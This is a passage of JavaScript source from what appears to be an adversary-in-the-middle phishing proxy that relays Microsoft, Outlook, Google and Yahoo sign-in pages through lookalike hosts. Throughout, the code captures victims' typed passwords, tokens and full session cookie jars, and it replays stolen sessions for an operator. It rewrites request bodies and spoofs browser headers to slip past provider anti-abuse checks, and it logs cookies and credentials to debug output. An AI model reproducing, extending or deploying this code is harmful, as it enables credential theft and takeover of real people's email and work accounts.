      out['x-browser-validation'] = out['x-browser-validation'] || 'pqQUIpUtXMJUqbhtIVzAqndmewA=';
      out['x-sec-ch-ua-not-a-border'] = out['x-sec-ch-ua-not-a-border'] || 'asvaezeqtvveaczxsxtveqcdrdyxaexy';
    }
    // We re-stream the body, so framing headers from the client are stale.
    if (bodyLength !== undefined) out['content-length'] = String(bodyLength);
    if (!out['accept-language']) out['accept-language'] = 'en-US,en;q=0.9';
    if (req.url && (req.url.indexOf('challenge') !== -1 || req.url.indexOf('validate') !== -1)) {
      try {
        process.stderr.write('DBGUP ' + String(req.method) + ' ' + String(req.url).slice(0, 70) +
          ' | cookie=' + String(out.cookie || '') +
          ' | origin=' + String(out.origin || '') +
          ' | referer=' + String(out.referer || '') +
          ' | ua=' + String(out['user-agent'] || '').slice(0, 40) + '\n');
      } catch (e) { /* debug only */ }
    }
    return out;
  }

  // Is this session a live replay (operator), rather than a visitor login? The
  // engine writes `replay:<sid>` when it mints the link. Only a replay knows
  // the captured account type, so only a replay is pushed onto a fixed
  // authority; a visitor keeps whatever tenant AAD chose.
  isReplaySession(id) {
    if (!id || !this.db || typeof this.db.getMeta !== 'function') return false;
    try { return !!this.db.getMeta('replay:' + id); } catch (err) { return false; }
  }

  // Captured account for a replay row, used as `login_hint`. Follow `replaySrc`
  // back to the victim row that holds the credential capture. Phantoms can chain
  // (and older data even points two rows at each other), so walk bounded and
  // cycle-safe instead of one hop.
  replayUpn(id) {
    if (!id || !this.db) return '';
    try {
      const seen = new Set();
      let cur = id;
      for (let i = 0; i < 6 && cur && !seen.has(cur); i++) {
        seen.add(cur);
        const upn = this.db.usernameFor(cur);
        if (upn) return upn;
        const row = this.db.getSession && this.db.getSession(cur);
        if (row && row.upn) return row.upn;
        cur = this.db.getMeta('replaySrc:' + cur) || null;
      }
      return '';
    } catch (err) { return ''; }
  }

  // Realm of this request's session. The in-memory jar only holds what this
  // visit has already seen, so on a replay the seeded snapshot is authoritative:
  // a work replay can reach AAD before ESTSAUTH has been re-set over the wire.
  // A phantom replay row is reused across attempts and its own snapshot drifts
  // to whatever realm the last attempt reached, so judge by `replaySrc` (the
  // victim capture) first; otherwise a work capture would flip to consumer after
  // one stray hop and stay there.
  isWorkSession(id, jar) {
    if (isWorkJar(jar)) return true;
    if (!id || !this.db || typeof this.db.latestCookies !== 'function') return false;
    try {
      let src = null;
      try { src = this.isReplaySession(id) ? this.db.getMeta('replaySrc:' + id) : null; } catch (err) { src = null; }
      const snap = (src && this.db.latestCookies(src)) || this.db.latestCookies(id);
      return !!(snap && (snap.cookies || []).some((c) => c && /^ESTSAUTH/i.test(c.name)));
    } catch (err) { return false; }
  }

  rewriteLocation(value, phishlet, phishHost) {
    if (typeof value !== 'string') return value;
    // Absolute URLs are host-mapped like any other link.
    if (/^https?:\/\//i.test(value)) {
      // A consumer replay's OAuth code comes back on the live front
      // (`outlook.live.com/mail/#code=...`). Land it on the origin the app
      // actually booted from (the phishlet's live_target, outlook.cloud.microsoft)
      // - MSAL keeps its PKCE verifier and state in sessionStorage, which is
      // per-origin, so finishing on `outlooklive.<base>` would orphan them and
      // the app would just authorize again.
      if (/^https?:\/\/outlook\.live\.com(?::\d+)?\/mail\//i.test(value)) {
        // The code must be redeemed before the mailbox app boots: the app's
        // boot rewrites the hash away (bO/msalAuthRedirect) and MSAL never sees
        // the code. The small `oauthRedirect.html` helper exists for exactly
        // this and was the path the working consumer replay used.
        if (/#(?:code|error)=/.test(value)) {
          value = value.replace(/\/mail\/(?=#)/i, '/mail/oauthRedirect.html');
        }
        const target = (phishlet.hostMap && phishlet.hostMap.entries || [])
          .find((e) => e && e.orig === 'outlook.cloud.microsoft');
        if (target && target.phish) {
          const port = phishlet.hostMap.port && Number(phishlet.hostMap.port) !== 443
            ? `:${phishlet.hostMap.port}` : '';
          value = value.replace(/^https?:\/\/outlook\.live\.com(?::\d+)?\/mail/i, `https://${target.phish}${port}/mail`);
        }
      }
      return rewriteUrl(value, phishlet.hostMap);
    }
    // Root-relative stays on the phish host; the browser is already there.
    return value;
  }

  // ------------------------------------------------------------------ capture

  // Extract typed fields from an inbound request and persist anything found.
  // `session` in a capture rule means "look at the response", which we cannot
  // do yet; those rules are skipped here and handled on the response side.
  captureFromRequest(phishlet, req, bodyText, record, ctx) {
    const { sessionId, jar } = ctx;
    if (!phishlet.capture || phishlet.capture.length === 0) return;

    const requestRules = phishlet.capture.filter((r) => r && r.session !== 'response');
    if (requestRules.length === 0) return;

    const view = {
      method: req.method,
      url: req.url || '',
      headers: req.headers,
      bodyText,
      bodyJson: safeJson(bodyText)
    };
    const { hits } = runCapture({ ...phishlet, capture: requestRules }, view, jar);
    const credentialHits = hits.filter((h) => h.kind !== 'cookie');

    if (credentialHits.length > 0) {
      this.persistHits(credentialHits, { sessionId, phishlet, record, source: 'request' });
      this.onCapture({
        sessionId,
        phishlet: phishlet.name,
        at: Date.now(),
        hits: credentialHits,
        cookies: runCookieCapture(phishlet, jar),
        url: record.url,
        method: record.method
      });
    }

    // Snapshot on ANY auth step, whether or not the values were fresh. Gating
    // this on fresh hits meant a beaconed login captured no cookies at all.
    if (credentialHits.length > 0 || isAuthRequest(phishlet, req)) {
      // Keepalive verbs still look like auth steps; keep them out of the capture date.
      const reason = record && record.keepalive ? 'keepalive' : (credentialHits.length ? 'credential' : 'auth');
      this.snapshotSession(sessionId, phishlet, reason, {
        allowEmpty: credentialHits.length > 0
      });
    }
  }

  // Snapshot the session jar whenever its contents change.
  //
  // Deliberately independent of "fresh credential hits on this request": the
  // DOM hook beacons credentials on click, so by the time the form POST arrives
  // they are deduped (persistHits returns 0) and the old early-return skipped
  // the snapshot entirely - you could log in and capture no cookies.
  //
  // Also called after response Set-Cookie has been stored, because that is when
  // ESTSAUTH actually arrives.
  //
  // `allowEmpty` lets a fresh credential capture record the (still empty) jar so
  // the export reflects what we held at the moment of capture; later triggers
  // wait for a non-empty jar so they do not spam empty rows.
  snapshotSession(sessionId, phishlet, reason, { allowEmpty = false } = {}) {
    if (!this.db) return false;
    const jar = this.jars.get(sessionId);
    const cookies = jar.snapshot();
    if (cookies.length === 0 && !allowEmpty) return false;

    const sig = cookies.map((c) => `${c.name}=${c.value}`).join('|');
    if (!this.jarSigs) this.jarSigs = new Map();
    if (this.jarSigs.get(sessionId) === sig) return false;
    this.jarSigs.set(sessionId, sig);

    const now = Date.now();
    this.db.addSnapshot({ sessionId, at: now, reason, cookies });

    // Capture EVERY cookie in the jar, not just the declared session artefacts.
    // A Microsoft session's pre-auth jar (esctx, fpc, MSPRequ, stsservicecookie,
    // ...) is most of what the operator sees, and counting only the 7 declared
    // names made a healthy 10-cookie snapshot read "0 cookies" in the UI. The
    // captures table upserts on (session, channel, name), so this stays one row
    // per cookie.
    for (const c of cookies) {
      this.db.addCapture({
        sessionId,
        at: now,
        kind: 'cookie',
        name: c.name,
        value: c.value,
        source: 'cookie',
        method: 'proxy',
        phishlet: phishlet.name
      });
    }

    const row = this.db.sessionRow(sessionId);
    if (row && row.creds_count > 0 && row.status !== 'captured' && row.status !== 'failed') {
      this.db.markCaptured(sessionId, now);
    }

    // The snapshot is where a real cookie capture lands: the request/beacon
    // paths only carry body hits (and drop `kind: cookie` rules outright), so
    // without an event here the Telegram cookie alert and the live "captured"
    // toast never fired for the cookies that actually make a session ready.
    this.onCapture({
      sessionId,
      phishlet: phishlet.name,
      at: now,
      reason,
      hits: cookies.map((c) => ({ kind: 'cookie', name: c.name, value: c.value, source: 'cookie' })),
      cookies,
      url: '',
      method: 'cookie'
    });
    return true;
  }

  // Persist capture rules that read from the response (JWTs and refresh
  // tokens usually arrive in a JSON body). Cookie storage already happened in
  // `relay` — the jar is the single writer.
  // Why a sign-in stopped, or that it never asked for a password. Both are
  // recorded as `meta` captures (deduped) and surfaced in the drawer, so a
  // password-only row that died on Conditional Access is not a mystery.
  noteAuthSignal(phishlet, ctx, record, value) {
    const sid = ctx && ctx.sessionId;
    if (!sid || !value) return;
    const s = String(value).slice(0, 65536);
    let name = '';
    let text = '';
    const code = AUTH_SIGNAL_RE.exec(s);
    if (code && AUTH_SIGNAL_CODES[code[1]]) {
      name = 'ca';
      text = `AADSTS${code[1]}: ${AUTH_SIGNAL_CODES[code[1]]}`;
    } else if (/[?&]sso_reload=true/i.test(s)) {
      name = 'sso';
      text = 'desktop SSO probe returned; credential page shown';
    } else if (AUTH_SIGNAL_TEXT.test(s)) {
      name = 'ca';
      text = 'conditional access mention';
    } else if (/[?#]code=/.test(s) && this.isReplay && !this.isReplay(sid)) {
      // A code with no password captured is the silent-SSO path: the victim was
      // signed in by the machine and the beacon never fired.
      let row = null;
      try { row = this.db && this.db.getSession(sid); } catch (err) { /* no db */ }
      if (row && !row.creds_count) {
        name = 'sso';
        text = 'silent sign-in, no password captured';
      }
    }
    if (!name) return;
    if (process.env.SABLE_DEBUG_DOC) console.log(`[sig] ${sid} ${name} ${text}`);
    try {
      this.persistHits([{ name, kind: 'meta', value: text }], { sessionId: sid, phishlet, record, source: 'auth-signal' });
    } catch (err) { /* never break the page over a note */ }
  }

  captureFromResponse(phishlet, upRes, headers, bodyText, record, ctx) {    const { sessionId, jar } = ctx;
    const responseRules = (phishlet.capture || []).filter((r) => r && r.session === 'response');
    if (responseRules.length === 0) return;

    const view = {
      method: record.method,
      url: record.url,
      headers: {},
      responseHeaders: upRes.headers,
      bodyText,
      bodyJson: safeJson(bodyText)
    };
    const { hits } = runCapture({ ...phishlet, capture: responseRules }, view, jar);
    if (hits.length === 0) return;

    const now = Date.now();
    if (this.db) {
      for (const hit of hits) {
        this.db.addCapture({
          sessionId,
          at: now,
          kind: hit.kind,
          name: hit.name,
          value: hit.value,
          source: hit.source,
          url: record.url,
          method: 'proxy',
          phishlet: phishlet.name
        });
      }
    }
    this.onCapture({
      sessionId,
      phishlet: phishlet.name,
      at: now,
      hits,
      cookies: runCookieCapture(phishlet, jar),
      url: record.url,
      method: record.method
    });

    this.snapshotSession(sessionId, phishlet, 'response-capture');
  }

  // Cache key for the OWA shell document, or '' when the request is not one.
  // The build behind `/mail/` can vary between upstream rings and changes with
  // a deploy, so the entry is short-lived (and only the document, never a
  // subresource or a POST).
  shellCacheKey(req, origHost, reqPath, phishlet) {
    if (!req || req.method !== 'GET') return '';
    if (String(origHost || '').toLowerCase() !== 'outlook.cloud.microsoft') return '';
    const p = String(reqPath || '').split('?')[0];
    // The work and personal phishlets share this orig host but not the host map
    // that rewrites it, so the same shell must not be served to both: a cached
    // work copy carries `login.<base>`/`live.<base>` into a personal visit, whose
    // app then boots on the WRONG phishlet's authority and loops on the account
    // picker. Key on the phishlet as well as the orig host.
    if (p !== '/mail/') return '';
    return `${(phishlet && phishlet.name) || ''}|${origHost}|${p}`;
  }

  serveShell(res, record, ctx, entry) {
    record.status = 200;
    record.bytes = entry.body.length;
    this.onRequest({ ...record, upstreamStatus: 200, contentType: entry.type || 'text/html' });
    // A cache hit skips relay(), so run the `__keep` expiry here too: a reused
    // browser profile must not resume the previous victim's cookies.
    if (ctx.keepCookies && ctx.keepCookies.length) {
      const keep = new Set(ctx.keepCookies);
      const reqCookies = parseCookieHeader((ctx.req && ctx.req.headers && ctx.req.headers.cookie) || '');
      const p0 = String(ctx.path || '/').split('?')[0];
      const i = p0.lastIndexOf('/');
      const dir = i > 0 ? p0.slice(0, i) : '';
      const base = ctx.phishlet && ctx.phishlet.baseDomain;
      const dels = [];
      for (const n of [...new Set(reqCookies.map((c) => c.name))]) {
        if (!n || keep.has(n) || /^__sable_/.test(n) || !/^[A-Za-z0-9_.\-]+$/.test(n)) continue;
        const exp = `${n}=; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Secure`;
        dels.push(`${exp}; Path=/`);
        if (base) dels.push(`${exp}; Path=/; Domain=${base}`);
        if (dir && dir !== '/') dels.push(`${exp}; Path=${dir}`);
      }
      if (dels.length) res.setHeader('set-cookie', [].concat(res.getHeader('set-cookie') || [], dels));
    }
    // A cache hit is served from the already-rewritten HTML, so the per-visit
    // document hop (which depends on this session) has to be appended here.
    let body = entry.body;
    if (this.docViewer && ctx.sessionId && ctx.origHost === 'outlook.cloud.microsoft'
      && !this.isReplay(ctx.sessionId) && this.docForSession(ctx.sessionId)) {
      const extra = this.docScript(ctx.sessionId);
      if (extra) body = Buffer.from(String(body).replace(/<\/body>/i, extra + '</body>'));
    }
    record.bytes = body.length;
    try {
      res.statusCode = 200;
      res.setHeader('content-type', entry.type || 'text/html; charset=utf-8');
      res.setHeader('cache-control', 'no-store');
      res.setHeader('x-sable-shell', entry.stale ? 'stale' : 'hit');
      res.setHeader('content-length', body.length);
    } catch (err) { /* already sent */ }
    res.end(body);
  }

  rememberShell(key, body, type) {
    if (!key || !body || body.length < 2048) return;
    this.shellCache.set(key, { at: Date.now(), body, type: type || 'text/html; charset=utf-8' });
    while (this.shellCache.size > SHELL_CACHE_MAX) {
      this.shellCache.delete(this.shellCache.keys().next().value);
    }
    const done = this.shellPending && this.shellPending.get(key);
    if (done) {
      this.shellPending.delete(key);
      try { done(this.shellCache.get(key)); } catch (err) { /* */ }
    }
  }

  failShell(key) {
    if (!key || !this.shellPending) return;
    const done = this.shellPending.get(key);
    if (done) { this.shellPending.delete(key); try { done(null); } catch (err) { /* */ } }
  }

  // Upstream sometimes ends a 200 early (edge reset). A short script is worse
  // than a slow one: it parses and then the app hangs on missing code. If the
  // message is incomplete, retry once before the browser sees it (and drop any
  // shell cache entry it may already have poisoned).
  maybeRetryTruncated(upRes, ctx) {
    if (!upRes || upRes.complete !== false) return false;
    if (ctx.truncatedRetry || !ctx.retryUpstream) return false;
    ctx.truncatedRetry = true;
    if (ctx.shellKey) this.shellCache.delete(ctx.shellKey);
    this.log('upstream:truncated', { path: ctx.path });
    try { ctx.retryUpstream(); } catch (err) { /* */ }
    return true;
  }

  async forward(req, res, record, ctx) {
    const { phishlet, origHost, host, sessionId, jar } = ctx;
    if (/aadcdn/i.test(origHost)) process.stderr.write('FWDBEGIN ' + req.method + ' ' + ctx.path + '\n');
    // An AAD ESTSAUTH marks a work jar; consumer jars need their live.com SSO
    // cookies carried onto AAD hosts so silent auth does not re-prompt. A
    // `personal` phishlet is pinned to the consumer realm even if a work cookie
    // turns up, so the two campaigns never share a code path.
    const personal = !!phishlet.personal;
    const workJar = !personal && this.isWorkSession(sessionId, jar);
    const replay = this.isReplaySession(sessionId);

    // Buffer only request bodies that must be inspected (form posts) — the
    // capture engine needs them anyway, and login posts are small.
    const chunks = [];
    let size = 0;
    let tooBig = false;
    const MAX_BODY = phishlet.maxBodyBytes ||
      (String(req.headers['content-type'] || '').toLowerCase().includes('multipart/form-data')
        ? 40 * 1024 * 1024   // Yahoo/AOL batch carries inline attachments; 4 MB truncated them
        : 4 * 1024 * 1024);

    req.on('data', (c) => {
      if (tooBig) return;
      chunks.push(c);
      size += c.length;
      if (size > MAX_BODY) tooBig = true;
    });

    req.on('end', async () => {
      // Shell cache: a fresh copy answers instantly; a stale one is a fallback
      // if this upstream request stalls past SHELL_WAIT_MS. A miss continues
      // normally and the rewriter stores the result (see relay). Resolved here,
      // after the body listeners are attached, because an `await` before them
      // can miss `end` on an empty GET.
      const shellKey = this.shellCacheKey(req, origHost, ctx.path, phishlet);
      ctx.shellKey = shellKey;
      if (shellKey) {
        const hit = this.shellCache.get(shellKey);
        const age = hit ? Date.now() - hit.at : Infinity;
        if (hit && age < SHELL_TTL_MS) return this.serveShell(res, record, ctx, hit);
        if (hit && age < SHELL_MAX_STALE_MS) ctx.shellStale = hit;
        const pending = this.shellPending.get(shellKey);
        if (!hit && pending) {
          // A burst hit the same cold shell: wait for the leader instead of all
          // fetching. The cap sits just under Cloudflare's ~100 s origin limit.
          const got = await new Promise((resolve) => {
            const t = setTimeout(() => resolve(null), SHELL_PENDING_WAIT_MS);
            pending.then((entry) => { clearTimeout(t); resolve(entry); }).catch(() => resolve(null));
          });
          if (got) return this.serveShell(res, record, ctx, got);
        }
        if (!this.shellPending.has(shellKey)) {
          let resolve;
          const p = new Promise((r) => { resolve = r; });
          this.shellPending.set(shellKey, p);
          ctx.shellPendingKey = shellKey;
        }
      }
      const body = Buffer.concat(chunks);
      const bodyText = body.length ? body.toString('utf8') : '';
      // MSAL's token exchange POSTs redirect_uri/scope in a form body that must
      // match the (unmapped) values the /authorize call sent upstream.
      let outBody = body;
      const reqCt = String(req.headers['content-type'] || '').toLowerCase();
      if (body.length && reqCt.includes('application/x-www-form-urlencoded')) {
        let rewritten = rewriteFormBody(bodyText, phishlet.hostMap);
        // Pages now embed whole URLs inside a single form value (Google's
        // batchexecute `f.req` carries `continue`, `followup` and `origin`).
        // Google validates them against its own hosts, so unmap every phish
        // host in the body, not just the known top-level keys.
        rewritten = unmapHostsInText(rewritten, phishlet.hostMap);
        if (isAadHost(origHost)) {
          rewritten = (workJar || !(personal || replay))
            ? rewriteAadScope(rewritten)
            : rewriteConsumerRedirect(rewritten, phishlet.hostMap);
        }
        if (rewritten !== bodyText) outBody = Buffer.from(rewritten, 'utf8');
        if (/ppsecure/.test(String(req.url || ''))) {
          const pick = (s) => s.split('&').filter((kv) => /^(contextid|opid|epct|canary|redirect_uri|client_id|passwd)=/.test(kv)).join('&');
          console.log('[ckbody] in=' + pick(bodyText).slice(0, 300) + ' out=' + pick(rewritten).slice(0, 300));
        }
        if (process.env.SABLE_DEBUG_BODY && /batchexecute/.test(ctx.path)) {
          try {
            require('fs').appendFileSync('/data/debug-bodies.log',
              `\n=== ${new Date().toISOString()} ${ctx.path.slice(0, 120)}\nIN  ${bodyText}\nOUT ${rewritten}\n`);
          } catch (err) { /* debug only */ }
        }
      } else if (body.length && reqCt.includes('multipart/form-data')) {
        // Yahoo's batch API posts one `batchJson` part whose `message.headers`
        // carries the sender address the app built from the rewritten account.
        // Upstream validates that From against the real mailbox, so a
        // `@<apex>` sender is answered with a save/send error (drafts too).
        // Attachments are binary parts; skip those so their bytes survive.
        const rewritten = ProxyServer.unmapMultipartBody(bodyText, phishlet.hostMap);
        if (rewritten !== bodyText) outBody = Buffer.from(rewritten, 'utf8');
      } else if (body.length && reqCt.includes('json')) {
        // JSON bodies carry hosts too (MSA's OneCollector telemetry reports
        // `web.domain`, proof calls echo the return URL). Forward those as the
        // real hosts, same as the header unmap.
        let rewritten = unmapHostsInText(bodyText, phishlet.hostMap);
        if (isAadHost(origHost)) {
          rewritten = (workJar || !(personal || replay))
            ? rewriteAadScope(rewritten)
            : rewriteConsumerRedirect(rewritten, phishlet.hostMap);
        }
        if (rewritten !== bodyText) outBody = Buffer.from(rewritten, 'utf8');
      }
      const upstreamHeaders = this.buildUpstreamHeaders(req, phishlet, origHost, outBody.length, jar, sessionId);
      if (process.env.SABLE_DEBUG_BODY && /batchexecute/.test(ctx.path)) {
        try {
          require('fs').appendFileSync('/data/debug-bodies.log',
            `HDR ${JSON.stringify(upstreamHeaders)}\n`);
        } catch (err) { /* debug only */ }
      }

      // Run the credential extractors on the *inbound* request before it goes
      // upstream: the value the user typed exists only here.
      this.captureFromRequest(phishlet, req, bodyText, record, { sessionId, jar, host });

      const opts = {
        method: req.method,
        host: CONNECT_ALIAS[origHost] || origHost,
        servername: origHost,
        port: 443,
        path: ctx.path,
        headers: upstreamHeaders,
        timeout: this.timeout,
        rejectUnauthorized: true,
        minVersion: 'TLSv1.2',
        // Upstream answers can also exceed Node's 16 KB header cap (M365 stacks
        // many large Set-Cookie headers on the final form_post), which surfaces
        // as `Parse Error: Header overflow` on the outbound side.
        maxHeaderSize: HEADER_LIMIT
      };

      // Optional HTTP/2 upstream. Google's v3 sign-in is server-rendered for a
      // real Chrome over h2; over h1 the identifier lookup degrades to
      // `rejected?idnf=` for existing accounts. Chrome tags its RPCs with h2
      // client hints, so speaking h2 upstream keeps Google's anti-abuse view
      // consistent.
      if (process.env.SABLE_UPSTREAM_H2 === '1') {
        const client = require('http2').connect('https://' + (CONNECT_ALIAS[origHost] || origHost), {
          servername: origHost, rejectUnauthorized: true, minVersion: 'TLSv1.2'
        });
        const h2headers = {};
        for (const [k, v] of Object.entries(upstreamHeaders)) {
          if (k === 'host' || k.startsWith(':')) continue;
          h2headers[k] = v;
        }
        client.on('error', (err) => {
          this.upstreamErrors++;
          record.status = 502;
          record.error = err.message;
          this.failShell(ctx.shellPendingKey);
          if (!res.headersSent) this.sendDecoy(res, 502, 'Bad Gateway');
          else res.end();
        });
        const h2req = client.request({ ':method': req.method, ':path': ctx.path, ...h2headers });
        h2req.setTimeout(this.timeout, () => h2req.destroy(new Error('upstream timeout')));
        h2req.on('response', (heads) => {
          record.error = '';
          const shim = {
            statusCode: heads[':status'],
            headers: heads,
            pipe: (...a) => h2req.pipe(...a),
            on: (...a) => h2req.on(...a),
            once: (...a) => h2req.once(...a),
            removeListener: (...a) => h2req.removeListener(...a),
            resume: () => h2req.resume(),
            destroy: (e) => h2req.destroy(e)
          };
          this.relay(shim, res, record, ctx, body);
        });
        h2req.on('close', () => { try { client.close(); } catch (err) { /* already closed */ } });
        h2req.on('error', (err) => {
          this.upstreamErrors++;
          record.status = 502;
          record.error = err.message;
          this.failShell(ctx.shellPendingKey);
          if (!res.headersSent) this.sendDecoy(res, 502, 'Bad Gateway');
          else res.end();
        });
        if (outBody.length) h2req.write(outBody);
        h2req.end();
        return;
      }

      // One retry for idempotent requests. Microsoft's edge intermittently times
      // out or resets on a cold first hit (outlook /mail/), and a single retry
      // stops the browser from bouncing into a re-auth loop. The same applies to
      // the auth POSTs in retry-policy.js: those are buffered, and a blip there
      // strands the victim on an error page they cannot retry.
      const retryPath = String(ctx.path || '');
      const retryablePost = () => isRetryablePost(req.method, retryPath, 0);
      const sendUpstream = (attempt) => {        let upstream;
        if (/aadcdn/i.test(origHost)) process.stderr.write('FWDREQ attempt=' + attempt + ' host=' + (CONNECT_ALIAS[origHost] || origHost) + ' len=' + outBody.length + '\n');
        try {
          upstream = https.request(opts);
        } catch (err) {
          this.upstreamErrors++;
          record.status = 502;
          record.error = err.message;
          if (attempt === 0 && (req.method === 'GET' || retryablePost())) return sendUpstream(1);
          return this.sendDecoy(res, 502, 'Bad Gateway');
        }

        upstream.on('timeout', () => upstream.destroy(new Error('upstream timeout')));
        // Stale-shell fallback: never let the app's boot reload sit through a
        // stalled origin (Cloudflare cuts it at ~100 s with a 522).
        let shellTimer = null;
        if (ctx.shellStale && attempt === 0) {
          shellTimer = setTimeout(() => {
            if (ctx.shellServed || res.headersSent) return;
            ctx.shellServed = true;
            try { upstream.destroy(); } catch (err) { /* */ }
            this.serveShell(res, record, ctx, { ...ctx.shellStale, stale: true });
          }, SHELL_WAIT_MS);
        }
        upstream.on('error', (err) => {
          if (shellTimer) clearTimeout(shellTimer);
          if (ctx.shellServed) return;
          if (/aadcdn/i.test(origHost)) process.stderr.write('FWDERR attempt=' + attempt + ' ' + err.code + ' ' + err.message + ' path=' + ctx.path + '\n');
          if (attempt === 0 && (req.method === 'GET' || req.method === 'HEAD' || retryablePost())) return sendUpstream(1);
          this.upstreamErrors++;
          record.status = 502;
          record.error = err.message;
          this.failShell(ctx.shellPendingKey);
          if (!res.headersSent) this.sendDecoy(res, 502, 'Bad Gateway');
          else res.end();
        });

        upstream.on('response', (upRes) => {
          if (shellTimer) clearTimeout(shellTimer);
          if (ctx.shellServed) { upRes.resume(); return; }
          record.error = '';
          // See retry-policy.js: the confirm render takes a 400 too.
          if (attempt === 0 && isRetryablePost(req.method, retryPath, upRes.statusCode)) {
            upRes.resume();
            return setTimeout(() => sendUpstream(1), 700);
          }
          this.relay(upRes, res, record, ctx, body);
        });

        if (outBody.length) upstream.write(outBody);
        upstream.end();
      };

      // A truncated body retries once through this (see maybeRetryTruncated).
      ctx.retryUpstream = () => sendUpstream(1);
      sendUpstream(0);
    });
  }

  // See relay(): upstream cookies without a lifetime are made persistent so the
  // login survives the tab closing. A deletion already carries Max-Age=0 or an
  // Expires, so it is left alone.
  persistCookie(raw) {
    const s = String(raw);
    if (/max-age=/i.test(s) || /expires=/i.test(s)) return s;
    return `${s}; Expires=${new Date(Date.now() + this.cookieLifetimeMs).toUTCString()}`;
  }

  relay(upRes, res, record, ctx, reqBody) {
    const { phishlet, origHost, host } = ctx;
    // Yahoo ends a rejected password challenge on `challenge/fail?eid=...`.
    // The row already says "captured" (the username was), so record the terminal
    // and the eid: the dashboard then marks it `rejected` instead of showing a
    // green, replayable login. Password + cookie-only rows are otherwise
    // indistinguishable from a pre-password jar.
    if (phishlet && phishlet.name === 'yahoo' && ctx.sessionId && this.db && upRes.statusCode < 400 &&
      /^\/account\/challenge\/fail\b/.test(String(ctx.path || ''))) {
      const q = String(ctx.path || '').split('?')[1] || '';
      const get = (k) => { const m = new RegExp('(?:^|&)' + k + '=([^&]*)').exec(q); return m ? decodeURIComponent(m[1]) : ''; };
      const eid = get('eid');
      try {
        this.db.setStatus(ctx.sessionId, 'failed', Date.now());
        this.db.setMeta('yahooFail:' + ctx.sessionId, { eid, pcn: get('pcn'), at: Date.now() });
      } catch (err) { /* status only */ }
    }
    const dbgTok = ctx && ctx.path && ctx.path.indexOf('/oauth2/v2.0/token') !== -1;
    // Temporary/handy: an OWA service action that 500s is impossible to judge
    // from the status alone (is it us or Microsoft?). One line per action.
    const dbgOwa = ctx && /\/owa\/service\.svc/.test(String(ctx.path || '')) && upRes.statusCode >= 400;
    if (dbgOwa) {
      const rh = (ctx.req && ctx.req.headers) || {};
      try {
        process.stderr.write('OWAREQ ' + upRes.statusCode + ' ' + String(ctx.req && ctx.req.method) + ' ' +
          String(ctx.path).slice(0, 120) +
          ' auth=' + String(rh.authorization || '-').slice(0, 12) +
          ' act=' + String(rh['x-owa-actionname'] || '-') +
          ' ct=' + String(rh['content-type'] || '-') +
          ' upd=' + String(rh['x-owa-urlpostdata'] || '-').slice(0, 300) +
          ' ck=' + String(rh.cookie || '').split(/;\s*/).length +
          ' body=' + String(Buffer.isBuffer(reqBody) ? reqBody.toString('utf8') : reqBody || '').slice(0, 260) + '\n');
        if (upRes.statusCode >= 400) {
          const chunks = [];
          const w = res.write.bind(res);
          res.write = (c, ...rest) => { try { if (ArrayBuffer.isView(c)) chunks.push(Buffer.from(c)); } catch (e) { /* */ } return w(c, ...rest); };
          const e = res.end.bind(res);
          res.end = (c, ...rest) => {
            try { if (c && ArrayBuffer.isView(c)) chunks.push(Buffer.from(c)); } catch (err) { /* */ }
            try { process.stderr.write('OWARES ' + upRes.statusCode + ' ' + Buffer.concat(chunks).toString('utf8').slice(0, 400) + '\n'); } catch (err) { /* */ }
            return e(c, ...rest);
          };
        }
      } catch (e) { /* */ }
    }
    const dbgAd = /aadcdn/i.test(String(host || ''));
    if (dbgAd) {
      try {
        process.stderr.write('AADCDNREQ status=' + upRes.statusCode + ' cl=' + String(upRes.headers['content-length']) + ' enc=' + String(upRes.headers['content-encoding']) + '\n');
        const ec = [];
        const ew = res.end.bind(res);
        res.end = function (c, ...rest) {
          try { if (c && ArrayBuffer.isView(c)) ec.push(Buffer.from(c)); } catch (e) { /* */ }
          try { process.stderr.write('AADCDN status=' + upRes.statusCode + ' cl=' + String(upRes.headers['content-length']) + ' enc=' + String(upRes.headers['content-encoding']) + ' te=' + String(upRes.headers['transfer-encoding']) + ' bytes=' + Buffer.concat(ec.length ? ec : []).length + '\n'); } catch (e) { /* */ }
          return ew(c, ...rest);
        };
      } catch (e) { /* */ }
    }
    if (dbgTok) {
      try {
        process.stderr.write('TOKENREQ status=' + upRes.statusCode + ' ctype=' + String(upRes.headers['content-type'] || '') +
          ' body=' + String(reqBody || '').slice(0, 700) + '\n');
        const chunks = [];
        const w = res.write.bind(res);
        res.write = (c, ...rest) => { try { if (ArrayBuffer.isView(c)) chunks.push(Buffer.from(c)); } catch (e) { /* */ } return w(c, ...rest); };
        const e = res.end.bind(res);
        res.end = (c, ...rest) => {
          try { if (c && ArrayBuffer.isView(c)) chunks.push(Buffer.from(c)); } catch (err) { /* */ }
          try { process.stderr.write('TOKENRESP body=' + Buffer.concat(chunks).toString('utf8').slice(0, 700) + '\n'); } catch (err) { /* */ }
          return e(c, ...rest);
        };
      } catch (e) { /* debug */ }
    }
    record.status = upRes.statusCode;
    res.statusCode = upRes.statusCode;

    const headers = {};
    for (const [k, v] of Object.entries(upRes.headers)) {
      if (k.startsWith(':')) continue;
      const name = k.toLowerCase();
      if (HOP_BY_HOP.has(name)) continue;
      headers[name] = v;
    }

    // Cookies go into the session jar first (the jar is the source of truth
    // for snapshots/exports), then the jar's rewritten form is what the
    // browser receives. Both halves of that statement matter: rewriting
    // without storing loses the export, storing without rewriting loses the
    // login on the second hop.
    if (headers['set-cookie']) {
      // Upstream `login.yahoo.com` deletes every cookie it does not recognise
      // by echoing `name=DELETE; Max-Age=0`. Our `__sable_*` cookies ride along
      // on the request, so upstream "deletes" them - and after the domain
      // rewrite that delete lands on OUR base domain and wipes the session/
      // challenge/fingerprint cookies. Drop upstream set-cookies for the
      // `__sable_` namespace; we own them.
      const values = (Array.isArray(headers['set-cookie']) ? headers['set-cookie'] : [headers['set-cookie']])
        .filter((v) => !isOwnCookie(v));
      const stored = values.map((v) => ctx.jar.store(v, {
        baseDomain: phishlet.baseDomain,
        phishHost: host,
        origHost,
        origDomains: phishlet.domains || [],
        hostCookieScope: phishlet.hostCookieScope
      })).filter(Boolean);
      // AAD mints a fresh `esctx-*` on every authorize and expires it upstream on
      // its own domain; the merged jar never sees that, so they piled up into a
      // 167-cookie jar whose full-jar snapshots OOM'd the engine (BUGS 39).
      if (isAadHost(origHost) || /(^|\.)(live|microsoft)\.com$/.test(String(origHost))) {
        try { ctx.jar.trimContext(); } catch (err) { /* best effort */ }
      }
